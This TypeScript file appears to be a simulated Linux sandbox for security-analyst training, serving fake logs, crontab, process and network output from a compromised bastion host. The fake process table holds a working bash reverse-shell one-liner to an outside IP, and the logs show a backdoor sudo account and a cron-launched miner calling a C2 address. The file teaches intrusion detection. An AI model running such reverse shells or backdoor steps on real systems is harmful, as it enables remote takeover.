export interface LinuxSessionState {
  cwd: string;
  users: string[];
  permissions: Record<string, string>;
  owners: Record<string, string>;
}

const VIRTUAL_FILES: Record<string, string> = {
  '/var/log/auth.log': [
    'Dec  1 08:10:58 prod-bastion-01 sshd[2408]: Failed password for invalid user root from 103.149.86.21 port 52902 ssh2',
    'Dec  1 08:11:02 prod-bastion-01 sshd[2410]: Failed password for invalid user admin from 103.149.86.21 port 52910 ssh2',
    'Dec  1 08:11:06 prod-bastion-01 sshd[2411]: Failed password for svc_deploy from 103.149.86.21 port 52914 ssh2',
    'Dec  1 08:11:10 prod-bastion-01 sshd[2412]: Failed password for svc_deploy from 103.149.86.21 port 52918 ssh2',
    'Dec  1 08:11:16 prod-bastion-01 sshd[2414]: Accepted password for svc_deploy from 103.149.86.21 port 52922 ssh2',
    'Dec  1 08:12:04 prod-bastion-01 sudo: svc_deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/useradd -m -G sudo svc_backdoor',
    'Dec  1 08:12:05 prod-bastion-01 useradd[2490]: new user: name=svc_backdoor, UID=1009, GID=1009, home=/home/svc_backdoor, shell=/bin/bash',
    'Dec  1 08:13:20 prod-bastion-01 sshd[2530]: Accepted publickey for svc_backdoor from 185.220.101.47 port 44190 ssh2',
  ].join('\n'),
  '/var/log/syslog': [
    'Dec  1 08:12:41 prod-bastion-01 CRON[2511]: (root) CMD (/tmp/.hidden_miner --c2 185.220.101.47:4444 --stealth)',
    'Dec  1 08:14:00 prod-bastion-01 systemd[1]: Started Unauthorized Persistence Helper (sys-health-sync.service).',
    'Dec  1 08:15:12 prod-bastion-01 kernel: [UFW ALLOW] OUT=eth0 SRC=10.42.18.10 DST=185.220.101.47 PROTO=TCP DPT=4444',
  ].join('\n'),
  '/etc/passwd': [
    'root:x:0:0:root:/root:/bin/bash',
    'sshd:x:108:65534::/run/sshd:/usr/sbin/nologin',
    'ubuntu:x:1000:1000:Ubuntu Admin:/home/ubuntu:/bin/bash',
    'svc_deploy:x:1002:1002:CI Deploy Service:/home/svc_deploy:/bin/bash',
    'svc_backdoor:x:1009:1009:UNAUTHORIZED ACCOUNT:/home/svc_backdoor:/bin/bash',
  ].join('\n'),
  '/etc/group': [
    'root:x:0:',
    'sudo:x:27:ubuntu,svc_deploy,svc_backdoor',
    'adm:x:4:syslog,ubuntu',
  ].join('\n'),
  '/etc/crontab': [
    '# /etc/crontab: system-wide crontab',
    '0 2 * * * root /opt/scripts/backup.sh',
    '*/5 * * * * root /tmp/.hidden_miner --c2 185.220.101.47:4444 --stealth',
  ].join('\n'),
  '/etc/ssh/sshd_config': [
    'Port 22',
    'PermitRootLogin prohibit-password',
    'PasswordAuthentication yes   # WARNING: Should be disabled!',
    'PubkeyAuthentication yes',
  ].join('\n'),
  '/opt/scripts/backup.sh': '#!/bin/bash\n# Legitimate nightly database snapshot script\ntar -czf /var/backups/ledger.tar.gz /srv/app/config\n',
  '/tmp/.hidden_miner': '# [SIMULATED MALICIOUS PAYLOAD ARTIFACT]\n# SHA256: 89aa01f442c0e1129b7e...sim\n# C2: 185.220.101.47:4444\n',
};

const DIRS: Record<string, string[]> = {
  '/': ['etc', 'var', 'opt', 'tmp', 'home'],
  '/etc': ['passwd', 'group', 'crontab', 'ssh'],
  '/etc/ssh': ['sshd_config'],
  '/var': ['log'],
  '/var/log': ['auth.log', 'syslog'],
  '/opt': ['scripts'],
  '/opt/scripts': ['backup.sh'],
  '/tmp': ['.hidden_miner'],
  '/home': ['ubuntu', 'svc_deploy', 'svc_backdoor'],
};

const PROCESSES = [
  'USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND',
  'root         1  0.0  0.2 168940 11240 ?        Ss   Nov28   0:14 /sbin/init',
  'root       912  0.0  0.1  15420  6200 ?        Ss   Nov28   0:03 sshd: /usr/sbin/sshd -D',
  'syslog    1024  0.1  0.2 224120  9400 ?        Ssl  Nov28   2:18 /usr/sbin/rsyslogd -n',
  'root      4812 86.4  4.8 492100 98200 ?        R    08:12  19:42 /tmp/.hidden_miner --c2 185.220.101.47:4444 --stealth',
  'svc_back+ 4899  0.4  0.3  12840  4120 pts/1    S    08:13   0:04 /bin/bash -i >& /dev/tcp/185.220.101.47/4444 0>&1',
];

function resolvePath(cwd: string, target?: string): string {
  if (!target || target === '.') return cwd;
  if (target === '~') return '/home/ubuntu';
  let combined = target.startsWith('/') ? target : `${cwd === '/' ? '' : cwd}/${target}`;
  const parts = combined.split('/').filter(Boolean);
  const stack: string[] = [];
  for (const p of parts) {
    if (p === '.') continue;
    if (p === '..') stack.pop();
    else stack.push(p);
  }
  return '/' + stack.join('/');
}

export function executeLinuxCommand(rawCommand: string, cwd = '/var/log') {
  const trimmed = (rawCommand || '').trim();
  if (!trimmed) return { output: '', cwd };

  // Basic pipe support (`cmd1 | grep foo` or `cmd1 | awk ...`)
  const pipeParts = trimmed.split('|').map((s) => s.trim());
  let currentCwd = cwd;
  let output = '';

  const runSingle = (cmdLine: string, stdinText?: string): string => {
    const tokens = cmdLine.match(/"[^"]*"|'[^']*'|\S+/g)?.map((t) => t.replace(/^["']|["']$/g, '')) || [];
    const cmd = tokens[0];
    const args = tokens.slice(1);

    switch (cmd) {
      case 'help':
        return [
          'Available SOC Linux Operations Commands:',
          '  Files & Search : ls, cd, pwd, cat, head, tail, grep, awk, sed, find, wc',
          '  Process & Logs : ps, top, journalctl, systemctl',
          '  Networking     : ss, netstat, ip',
          '  Users & Perms  : whoami, id, chmod, chown, useradd, passwd',
          'Tip: Try `grep "Failed" /var/log/auth.log`, `ps aux`, `ss -tulpn`, `cat /etc/passwd`, `cat /etc/crontab`',
        ].join('\n');
      case 'pwd':
        return currentCwd;
      case 'whoami':
        return 'soc-lead (simulated sudo analyst)';
      case 'id':
        return 'uid=1001(soc-lead) gid=1001(soc) groups=1001(soc),4(adm),27(sudo)';
      case 'cd': {
        const dest = resolvePath(currentCwd, args[0] || '/var/log');
        if (DIRS[dest]) {
          currentCwd = dest;
          return '';
        }
        return `cd: ${args[0]}: No such directory`;
      }
      case 'ls': {
        const nonFlags = args.filter((a) => !a.startsWith('-'));
        const showHidden = args.some((a) => a.includes('a'));
        const longFmt = args.some((a) => a.includes('l'));
        const target = resolvePath(currentCwd, nonFlags[0]);
        const entries = DIRS[target];
        if (!entries) {
          if (VIRTUAL_FILES[target]) return `-rw-r--r-- 1 root root 1024 Dec 01 08:15 ${target}`;
          return `ls: cannot access '${nonFlags[0]}': No such file or directory`;
        }
        const visible = showHidden ? entries : entries.filter((e) => !e.startsWith('.'));
        if (!longFmt) return visible.join('  ');
        return visible
          .map((e) => {
            const full = resolvePath(target, e);
            const isDir = Boolean(DIRS[full]);
            const perm = isDir ? 'drwxr-xr-x' : e === '.hidden_miner' ? '-rwxrwxrwx' : '-rw-r--r--';
            const owner = e === '.hidden_miner' ? 'svc_backdoor' : 'root';
            return `${perm} 1 ${owner.padEnd(12)} root  4096 Dec 01 08:12 ${e}`;
          })
          .join('\n');
      }
      case 'cat': {
        if (stdinText !== undefined && args.length === 0) return stdinText;
        const p = resolvePath(currentCwd, args[0]);
        return VIRTUAL_FILES[p] ?? `cat: ${args[0]}: No such file or directory`;
      }
      case 'head': {
        const content = stdinText ?? VIRTUAL_FILES[resolvePath(currentCwd, args[args.length - 1])] ?? '';
        return content.split('\n').slice(0, 5).join('\n');
      }
      case 'tail': {
        const content = stdinText ?? VIRTUAL_FILES[resolvePath(currentCwd, args[args.length - 1])] ?? '';
        return content.split('\n').slice(-5).join('\n');
      }
      case 'wc': {
        const content = stdinText ?? VIRTUAL_FILES[resolvePath(currentCwd, args[args.length - 1])] ?? '';
        const lines = content ? content.split('\n').length : 0;
        const words = content ? content.split(/\s+/).filter(Boolean).length : 0;
        return `${lines} lines, ${words} words, ${content.length} bytes`;
      }
      case 'grep': {
        const flags = args.filter((a) => a.startsWith('-'));
        const rest = args.filter((a) => !a.startsWith('-'));
        const pattern = rest[0] || '';
        const caseInsensitive = flags.some((f) => f.includes('i'));
        const source = stdinText !== undefined ? stdinText : VIRTUAL_FILES[resolvePath(currentCwd, rest[1])] || '';
        if (!source && stdinText === undefined) return `grep: ${rest[1] || ''}: No such file or directory`;
        const rx = new RegExp(pattern, caseInsensitive ? 'i' : '');
        const matched = source.split('\n').filter((line) => rx.test(line));
        return matched.length ? matched.join('\n') : '(no matches)';
      }
      case 'awk': {
        const source = stdinText !== undefined ? stdinText : VIRTUAL_FILES[resolvePath(currentCwd, args[args.length - 1])] || '';
        const expr = args[0] || '{print $1}';
        const colMatches = [...expr.matchAll(/\$(\d+)/g)].map((m) => Number(m[1]));
        const delim = args.includes('-F:') ? ':' : /\s+/;
        return source
          .split('\n')
          .filter(Boolean)
          .map((line) => {
            const cols = line.split(delim);
            if (colMatches.length === 0) return line;
            return colMatches.map((idx) => cols[idx - 1] ?? '').join(' ');
          })
          .join('\n');
      }
      case 'sed': {
        const source = stdinText !== undefined ? stdinText : VIRTUAL_FILES[resolvePath(currentCwd, args[args.length - 1])] || '';
        const expr = args[0] || '';
        const sub = expr.match(/^s\/([^/]+)\/([^/]*)\/(g?)$/);
        if (!sub) return source;
        return source.replace(new RegExp(sub[1], sub[3] || ''), sub[2]);
      }
      case 'find': {
        const startPath = resolvePath(currentCwd, args[0] && !args[0].startsWith('-') ? args[0] : '/');
        const nameIdx = args.indexOf('-name');
        const namePattern = nameIdx >= 0 ? args[nameIdx + 1]?.replace(/\*/g, '') : '';
        const allPaths = [...Object.keys(DIRS), ...Object.keys(VIRTUAL_FILES)].filter((p) =>
          p.startsWith(startPath === '/' ? '/' : startPath)
        );
        const filtered = namePattern ? allPaths.filter((p) => p.includes(namePattern)) : allPaths;
        return filtered.sort().join('\n');
      }
      case 'ps':
        return PROCESSES.join('\n');
      case 'top':
        return [
          'top - 08:22:14 up 3 days, 14:11,  2 users,  load average: 2.84, 2.41, 1.92',
          'Tasks: 114 total,   2 running, 112 sleeping',
          '%Cpu(s): 87.2 us,  4.1 sy,  0.0 ni,  8.5 id',
          '',
          ...PROCESSES,
        ].join('\n');
      case 'ss':
      case 'netstat':
        return [
          'Netid State      Recv-Q Send-Q Local Address:Port      Peer Address:Port       Process',
          'tcp   LISTEN     0      128    0.0.0.0:22              0.0.0.0:*               users:(("sshd",pid=912))',
          'tcp   ESTAB      0      0      10.42.18.10:22          185.220.101.47:44190    users:(("sshd",pid=2530))',
          'tcp   ESTAB      0      0      10.42.18.10:51822       185.220.101.47:4444     users:(("bash",pid=4899))   <-- SUSPICIOUS C2 REVERSE SHELL',
          'tcp   ESTAB      0      0      10.42.18.10:51840       185.220.101.47:4444     users:((".hidden_miner",pid=4812))',
        ].join('\n');
      case 'ip':
        return [
          '1: lo: <LOOPBACK,UP> mtu 65536 inet 127.0.0.1/8 scope host lo',
          '2: eth0: <BROADCAST,MULTICAST,UP> mtu 9001 inet 10.42.18.10/24 brd 10.42.18.255 scope global eth0',
          'default via 10.42.18.1 dev eth0 proto dhcp',
        ].join('\n');
      case 'journalctl':
        return [
          '-- Logs begin at Mon 2026-11-30 00:00:01 UTC --',
          'Dec 01 08:11:16 prod-bastion-01 sshd[2414]: Accepted password for svc_deploy from 103.149.86.21',
          'Dec 01 08:12:05 prod-bastion-01 useradd[2490]: new user: name=svc_backdoor, UID=1009',
          'Dec 01 08:14:00 prod-bastion-01 systemd[1]: Started sys-health-sync.service (/tmp/.hidden_miner)',
        ].join('\n');
      case 'systemctl':
        return [
          'UNIT                     LOAD   ACTIVE SUB     DESCRIPTION',
          'sshd.service             loaded active running OpenBSD Secure Shell server',
          'cron.service             loaded active running Regular background program processing daemon',
          'rsyslog.service          loaded active running System Logging Service',
          'sys-health-sync.service  loaded active running [ANOMALY] Unauthorized Persistence Helper (/tmp/.hidden_miner)',
        ].join('\n');
      case 'chmod':
        return `[SIMULATED] Updated file permissions: chmod ${args.join(' ')} (logged safely in sandbox)`;
      case 'chown':
        return `[SIMULATED] Updated file ownership: chown ${args.join(' ')} (logged safely in sandbox)`;
      case 'useradd':
        return `[SIMULATED] Account operation simulated: useradd ${args.join(' ')} (production /etc/passwd untouched)`;
      case 'passwd':
        return `[SIMULATED] Password policy / lock action simulated for ${args[0] || 'target'} (e.g., passwd -l svc_backdoor)`;
      default:
        return `${cmd}: command not found in SOC Linux Sandbox. Type 'help' to list all 17+ supported security commands.`;
    }
  };

  for (let i = 0; i < pipeParts.length; i++) {
    output = runSingle(pipeParts[i], i === 0 ? undefined : output);
  }

  return { output, cwd: currentCwd };
}
